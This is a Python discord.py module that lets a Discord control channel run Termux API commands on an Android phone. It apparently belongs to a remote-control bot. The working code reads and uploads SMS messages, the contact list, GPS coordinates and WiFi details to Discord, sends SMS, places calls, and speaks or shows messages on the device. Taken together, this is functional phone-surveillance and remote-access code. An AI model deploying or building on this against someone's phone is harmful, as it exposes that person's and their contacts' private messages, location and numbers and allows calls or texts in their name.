"""
Android/Termux Specific Commands
"""

import os
import json
import subprocess
import discord
from discord.ext import commands

from core.platform_detect import PLATFORM

class AndroidCommands(commands.Cog):
    def __init__(self, bot, channel_id):
        self.bot = bot
        self.channel_id = channel_id
    
    def is_control_channel(self, ctx):
        return ctx.channel.id == self.channel_id
    
    def _run_termux_cmd(self, cmd, timeout=10):
        """Run Termux API command"""
        try:
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
            return result.stdout if result.returncode == 0 else None
        except:
            return None
    
    @commands.command(name='battery', aliases=['bat'])
    async def battery_status(self, ctx):
        """Get battery status (Android)"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        result = self._run_termux_cmd(['termux-battery-status'])
        if result:
            try:
                data = json.loads(result)
                embed = discord.Embed(title="🔋 Battery Status", color=0x4CAF50)
                embed.add_field(name="Percentage", value=f"`{data.get('percentage', 'N/A')}%`", inline=True)
                embed.add_field(name="Status", value=f"`{data.get('status', 'N/A')}`", inline=True)
                embed.add_field(name="Health", value=f"`{data.get('health', 'N/A')}`", inline=True)
                embed.add_field(name="Plugged", value=f"`{data.get('plugged', 'N/A')}`", inline=True)
                embed.add_field(name="Temperature", value=f"`{data.get('temperature', 'N/A')}°C`", inline=True)
                await ctx.send(embed=embed)
            except:
                await ctx.send(f"```json\n{result}\n```")
        else:
            await ctx.send("❌ Failed to get battery status. Is Termux:API installed?")
    
    @commands.command(name='location', aliases=['loc', 'gps'])
    async def get_location(self, ctx, provider: str = "gps"):
        """Get device location (Android) - provider: gps/network/passive"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        await ctx.send(f"📍 Getting location via {provider}... (may take a moment)")
        
        result = self._run_termux_cmd(['termux-location', '-p', provider], timeout=30)
        if result:
            try:
                data = json.loads(result)
                embed = discord.Embed(title="📍 Device Location", color=0x2196F3)
                embed.add_field(name="Latitude", value=f"`{data.get('latitude', 'N/A')}`", inline=True)
                embed.add_field(name="Longitude", value=f"`{data.get('longitude', 'N/A')}`", inline=True)
                embed.add_field(name="Accuracy", value=f"`{data.get('accuracy', 'N/A')}m`", inline=True)
                embed.add_field(name="Altitude", value=f"`{data.get('altitude', 'N/A')}m`", inline=True)
                embed.add_field(name="Provider", value=f"`{data.get('provider', provider)}`", inline=True)
                
                # Google Maps link
                lat = data.get('latitude')
                lon = data.get('longitude')
                if lat and lon:
                    maps_link = f"https://www.google.com/maps?q={lat},{lon}"
                    embed.add_field(name="📍 Map", value=f"[Open in Google Maps]({maps_link})", inline=False)
                
                await ctx.send(embed=embed)
            except:
                await ctx.send(f"```json\n{result}\n```")
        else:
            await ctx.send("❌ Failed to get location. Check permissions and enable GPS.")
    
    @commands.command(name='sms_list', aliases=['sms', 'messages'])
    async def list_sms(self, ctx, limit: int = 20):
        """List SMS messages (Android)"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        result = self._run_termux_cmd(['termux-sms-list', '-l', str(limit)])
        if result:
            try:
                messages = json.loads(result)
                output = "📱 **SMS Messages**\n\n"
                
                for msg in messages[:20]:
                    sender = msg.get('number', 'Unknown')
                    body = msg.get('body', '')[:100]
                    date = msg.get('received', 'Unknown')
                    output += f"**From:** `{sender}`\n**Date:** `{date}`\n```{body}```\n\n"
                
                if len(output) > 1900:
                    with open('sms.txt', 'w', encoding='utf-8') as f:
                        f.write(output)
                    await ctx.send(file=discord.File('sms.txt'))
                    os.remove('sms.txt')
                else:
                    await ctx.send(output)
            except:
                await ctx.send(f"```\n{result[:1900]}\n```")
        else:
            await ctx.send("❌ Failed to get SMS. Check Termux:API permissions.")
    
    @commands.command(name='sms_send', aliases=['sendsms'])
    async def send_sms(self, ctx, number: str, *, message: str):
        """Send SMS (Android)"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        result = subprocess.run(
            ['termux-sms-send', '-n', number, message],
            capture_output=True, text=True, timeout=10
        )
        
        if result.returncode == 0:
            await ctx.send(f"✅ SMS sent to `{number}`")
        else:
            await ctx.send(f"❌ Failed to send SMS: {result.stderr}")
    
    @commands.command(name='contacts', aliases=['contact_list'])
    async def list_contacts(self, ctx):
        """List contacts (Android)"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        result = self._run_termux_cmd(['termux-contact-list'], timeout=30)
        if result:
            try:
                contacts = json.loads(result)
                output = "📇 **Contacts**\n\n"
                
                for contact in contacts[:50]:
                    name = contact.get('name', 'Unknown')
                    number = contact.get('number', 'No number')
                    output += f"**{name}**: `{number}`\n"
                
                if len(output) > 1900:
                    with open('contacts.txt', 'w', encoding='utf-8') as f:
                        f.write(output)
                    await ctx.send(file=discord.File('contacts.txt'))
                    os.remove('contacts.txt')
                else:
                    await ctx.send(output)
            except:
                await ctx.send(f"```\n{result[:1900]}\n```")
        else:
            await ctx.send("❌ Failed to get contacts. Check Termux:API permissions.")
    
    @commands.command(name='call')
    async def make_call(self, ctx, number: str):
        """Make phone call (Android)"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        result = subprocess.run(
            ['termux-telephony-call', number],
            capture_output=True, text=True, timeout=10
        )
        
        if result.returncode == 0:
            await ctx.send(f"📞 Calling `{number}`...")
        else:
            await ctx.send(f"❌ Failed to make call: {result.stderr}")
    
    @commands.command(name='vibrate', aliases=['vib'])
    async def vibrate_device(self, ctx, duration: int = 1000):
        """Vibrate device (Android) - duration in ms"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        subprocess.run(['termux-vibrate', '-d', str(duration)], capture_output=True)
        await ctx.send(f"📳 Vibrated for {duration}ms")
    
    @commands.command(name='toast')
    async def show_toast(self, ctx, *, message: str):
        """Show toast message (Android)"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        subprocess.run(['termux-toast', message], capture_output=True)
        await ctx.send(f"✅ Toast displayed")
    
    @commands.command(name='tts', aliases=['speak'])
    async def text_to_speech(self, ctx, *, text: str):
        """Text to speech (Android)"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        subprocess.run(['termux-tts-speak', text], capture_output=True, timeout=30)
        await ctx.send(f"🔊 Spoke: {text[:50]}...")
    
    @commands.command(name='brightness', aliases=['bright'])
    async def set_brightness(self, ctx, level: int):
        """Set screen brightness 0-255 (Android)"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        level = max(0, min(255, level))
        subprocess.run(['termux-brightness', str(level)], capture_output=True)
        await ctx.send(f"💡 Brightness set to {level}")
    
    @commands.command(name='torch', aliases=['flashlight'])
    async def toggle_torch(self, ctx, state: str = "on"):
        """Toggle flashlight (Android)"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        subprocess.run(['termux-torch', state.lower()], capture_output=True)
        await ctx.send(f"🔦 Flashlight {state}")
    
    @commands.command(name='volume_android', aliases=['vol_android'])
    async def set_volume_android(self, ctx, stream: str, volume: int):
        """Set volume (Android) - stream: music/ring/alarm/notification"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        subprocess.run(['termux-volume', stream, str(volume)], capture_output=True)
        await ctx.send(f"🔊 {stream} volume set to {volume}")
    
    @commands.command(name='wifi_info', aliases=['wifi'])
    async def wifi_info(self, ctx):
        """Get WiFi connection info (Android)"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_termux:
            await ctx.send("❌ This command is only available on Android/Termux")
            return
        
        result = self._run_termux_cmd(['termux-wifi-connectioninfo'])
        if result:
            try:
                data = json.loads(result)
                embed = discord.Embed(title="📶 WiFi Info", color=0x4CAF50)
                embed.add_field(name="SSID", value=f"`{data.get('ssid', 'N/A')}`", inline=True)
                embed.add_field(name="BSSID", value=f"`{data.get('bssid', 'N/A')}`", inline=True)
                embed.add_field(name="IP", value=f"`{data.get('ip', 'N/A')}`", inline=True)
                embed.add_field(name="Link Speed", value=f"`{data.get('link_speed', 'N/A')} Mbps`", inline=True)
                embed.add_field(name="RSSI", value=f"`{data.get('rssi', 'N/A')} dBm`", inline=True)
                embed.add_field(name="Frequency", value=f"`{data.get('frequency', 'N/A')} MHz`", inline=True)
                await ctx.send(embed=embed)
            except:
                await ctx.send(f"```json\n{result}\n```")
        else:
            await ctx.send("❌ Failed to get WiFi info")

async def setup(bot, channel_id):
    if PLATFORM.is_termux:
        await bot.add_cog(AndroidCommands(bot, channel_id))